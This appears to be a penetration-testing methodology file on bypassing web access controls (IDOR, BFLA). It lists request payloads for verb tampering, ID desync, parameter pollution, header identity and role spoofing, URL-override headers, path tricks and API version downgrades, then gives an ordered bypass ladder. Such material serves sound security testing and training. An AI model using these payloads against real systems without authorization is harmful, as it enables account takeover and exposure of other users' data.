# Access-Control Bypass

When a naïve id swap is blocked (403/404/own-data), the check exists — but it may only
cover *one shape* of the request. This file is the ladder of ways to deliver the same
foreign object reference through a path the authorization layer doesn't inspect. **The
session never changes** (keep account A's cookie/token); only the request's verb, body
shape, id location, content-type, version, or headers change.

Root cause of almost every entry: **two components disagree** — a front-end/gateway
authz filter vs the app router, a validator vs the ORM, a route matcher vs the handler.
Find the disagreement and put your id on the side that isn't checked.

---

## 1. HTTP verb / method tampering ★

Read and write are separate code paths; guards are often applied unevenly.
```http
GET    /api/user/1025     403      ← the read is guarded
POST   /api/user/1025     ?        ← try every other verb
PUT    /api/user/1025     200      ← the write isn't
PATCH  /api/user/1025
DELETE /api/user/1025
HEAD   /api/user/1025              ← may run GET handler minus the auth filter
OPTIONS/TRACE/CONNECT             ← occasionally slip
```
- **Method-override** when the real verb is blocked at the edge:
  ```http
  POST /api/user/1025
  X-HTTP-Method-Override: DELETE        (also X-Method-Override, _method=DELETE)
  ```
- PortSwigger/OWASP: a URL restricted only for `POST` may be reachable via `GET`, and
  vice-versa ([PortSwigger](https://portswigger.net/web-security/access-control);
  [OWASP API5](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/)).

## 2. ID placement — move / duplicate / desync ★

The check may read the id from only one place. Move it, or **put your id where the guard
looks and the victim's where the data layer looks.**
```http
# relocate
GET  /api/doc/1024              →  GET  /api/doc?id=1025
POST /api/doc {"id":1024}       →  POST /api/doc/1025
                                →  add header  X-User-Id: 1025 / X-Account-Id: 1025

# add an id the endpoint infers from session but still honors
GET /api/profile               →  GET /api/profile?user_id=1025

# desync: guard checks the path, handler trusts the body
POST /api/order/1024   body:{"orderId":1025}
```
⚑ Many frameworks resolve "current object" from the body/query but authorize on the path
(or the reverse). Duplicating the id across both is the highest-yield bypass after verb
tampering.

## 3. HTTP parameter pollution (HPP) ★

Duplicate the parameter; the guard and the data layer may pick different occurrences
(first / last / concatenated) ([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities);
[PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/)):
```http
GET /api/account?id=1024&id=1025
POST /api/account      id=1024&id=1025
# mixed locations also count as pollution:
POST /api/account?id=1024     body: id=1025
```
Platform picks: PHP/last, ASP/concat(`1024,1025`), Express/array, JSP/first — test both
orders.

## 4. Array / JSON wrapping & type juggling

Change the *type* of the id so a shallow validator passes but the DB resolves the row
([PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/);
[Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities)):
```json
{"id": 1025}                     baseline
{"id": [1025]}                   array wrap
{"id": [1024, 1025]}             array with your own + victim
{"id": {"id": 1025}}             object wrap
{"id": "1025"}                   int→string
{"id": 1025.0}  {"id": "00001025"}  {"id": -1}  {"id": "*"}  {"id": true}
{"id": "1024,1025"}              delimited multi
```

## 5. Content-type / body-format switch

A different parser/binder may skip the check applied to the original format
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities)):
```http
Content-Type: application/json            {"id":1025}
Content-Type: application/x-www-form-urlencoded   id=1025
Content-Type: application/xml             <req><id>1025</id></req>
Content-Type: multipart/form-data         (id part)
Content-Type: text/plain                  id=1025
```
Also toggle `Accept:` — some stacks branch authz on response negotiation.

## 6. API version downgrade / parallel routes ★

Old or internal versions outlive the fix ([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities)):
```http
POST /api/v2/orders/1025   403    →    POST /api/v1/orders/1025   200
                                       /api/beta/…  /internal/…  /legacy/…  /mobile/…
GET /api/v3/users/1025            →    GET /api/v1/users/1025  (older serializer leaks more)
```
Also try host/path variants: `api.`/`api-internal.`/`admin.` subdomains, `/graphql` vs
REST for the same object.

## 7. Trailing chars, extensions & path normalization

The route matcher and the authz filter can disagree on the canonical path
([PortSwigger](https://portswigger.net/web-security/access-control)):
```http
/api/user/1025        /api/user/1025/            (trailing slash)
/api/user/1025.json   /api/user/1025.html        (extension; Spring useSuffixPatternMatch)
/api/user/1025%00     /api/user/1025%20   /api/user/1025;x=y      (null/space/matrix)
/API/USER/1025        /Api/User/1025             (case)
//api//user/1025      /api/./user/1025  /api/foo/../user/1025     (dot/double-slash)
/api/user/1025#       /api/user/1025?            (fragment/empty query)
```

## 8. Front-end authorization header overrides ★

Front-end/WAF authorizes on the request line; the back-end routes on an override header
([PortSwigger](https://portswigger.net/web-security/access-control)):
```http
GET /
X-Original-URL: /api/admin/users/1025
```
```http
GET /
X-Rewrite-URL: /api/admin/users/1025
```
Also try: `X-Forwarded-Path`, `X-Override-URL`, and sending the restricted path in both
the line and the header with different values.

## 9. Header-based identity / role / tenant spoofing ★

Micro-service meshes trust gateway-injected identity headers — which you can often set
yourself if you reach the service directly or the gateway doesn't strip them:
```http
X-User-Id: 1025            X-User: victim@test
X-Account-Id: 1025         X-Customer-Id: 1025
X-Tenant-Id: orgB          X-Org-Id: 2         (cross-tenant)
X-Role: admin              X-Roles: admin      X-Is-Admin: true
X-Forwarded-User: admin    X-Forwarded-Groups: admin
X-Auth-Request-User: admin X-Remote-User: admin
```
⚑ Combine with §6 (hit `/internal/` or an `api-internal` host) — services behind the
gateway frequently have *no* authz of their own.

## 10. Referer / Origin-gated access

If access is granted when a header "looks internal," forge it
([PortSwigger](https://portswigger.net/web-security/access-control)):
```http
GET /api/admin/users/1025
Referer: https://app.target/admin
Origin:  https://app.target
```

## 11. Forced browsing to unprotected functions (BFLA)

Call privileged/unlinked endpoints directly; don't assume path = privilege
([OWASP API5](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/)):
```http
GET  /api/admin/v1/users/all
GET  /api/users/export_all
POST /api/invites/new   {"email":"‹you›","role":"admin"}
GET  /administrator-panel-yb556        (path found in JS, not server-gated)
```
Grep JS bundles and `robots.txt`/sitemaps for hidden paths; wordlist the obvious admin
routes.

## 12. Multi-step / state-machine skips

Guards applied to early steps, not the final submit ([PortSwigger](https://portswigger.net/web-security/access-control)):
```
step1 (owner-checked) → step2 (owner-checked) → step3 submit  ← post this directly
POST /api/checkout/confirm {"orderId":1025}
```
Also: replay a completed step, reorder steps, or reuse a step-1 token/id in a later,
unguarded step (second-order, `01` §8).

---

## Bypass ladder (run in this order)

```
1. naïve swap                         (catalog §A/§B/§C)
2. verb tamper + method override       (§1)
3. id placement move/duplicate/desync  (§2)
4. HPP                                  (§3)
5. array/JSON wrap + type juggle        (§4)
6. content-type switch                  (§5)
7. API version downgrade / parallel     (§6)
8. trailing chars / normalization       (§7)
9. X-Original-URL / X-Rewrite-URL        (§8)
10. identity/role/tenant header spoof    (§9)
11. Referer/Origin gate                  (§10)
12. forced browse + multi-step skip      (§11/§12)
```
After each rung, re-run the two-account check: **A's session returning B's object = win.**
Automate the whole ladder with Burp **Autorize** / **Auth Analyzer** (`08`) so every
request in your proxy history is replayed with A's low-priv token.
